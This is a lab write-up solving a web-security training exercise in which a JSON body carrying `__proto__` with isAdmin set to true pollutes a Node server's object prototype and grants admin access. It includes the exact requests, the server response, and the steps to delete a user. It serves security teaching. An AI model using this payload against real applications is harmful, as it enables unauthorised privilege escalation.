# Lab 6 — Privilege escalation via server-side prototype pollution

- **Lab Name:** Privilege escalation via server-side prototype pollution
- **Vulnerability Type:** Server-side Prototype Pollution → Privilege Escalation
- **Difficulty:** Practitioner
- **Status:** SOLVED 28 Nov 2026 (banner-verified)
- **Instance:** https://0a4f000403b2f09e8109523100360014.web-security-academy.net/

## Solution

Log in as `wiener:peter`. **Important:** these Node labs expect JSON —
`POST /login` with a form-encoded body returns HTTP 500
(`Unexpected "username="`), so log in with a JSON body:

```json
POST /login
{"username": "wiener", "password": "peter", "csrf": "<token>"}
```

The address-change feature posts JSON to `/my-account/change-address` and
the server unsafely merges it into the user object. Pollute the prototype
with `isAdmin`:

```json
POST /my-account/change-address
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "<sessionId>",
  "__proto__": {"isAdmin": true}
}
```

Response:

```json
{"username":"wiener","firstname":"Peter","lastname":"Wiener",
 "address_line_1":"Wiener HQ","address_line_2":"One Wiener Way",
 "city":"Wienerville","postcode":"BU1 1RP","country":"UK","isAdmin":true}
```

Refresh `/my-account` — an admin-panel link appears. Go to `/admin` and
delete **carlos**. The "Congratulations, you solved the lab!" banner appears.

## Practical Explanation

The server merges client JSON into a server-side object with a recursive
merge that follows `__proto__`. The merged `isAdmin` lands on
`Object.prototype`, so every object created afterwards — including the user
object built for the response — inherits `isAdmin: true`. The application
never checks that the property is an *own* property, so the inherited value
is treated as a real privilege.

## Lessons Learned

- `__proto__` in a JSON body is the first thing to test on any endpoint
  that merges JSON into objects.
- A 500 with `Unexpected "username="` means the endpoint parses JSON —
  switch from form-encoded to a JSON body.
- Server-side pollution persists in the Node process: once polluted, every
  later request sees the polluted prototype until the server restarts.
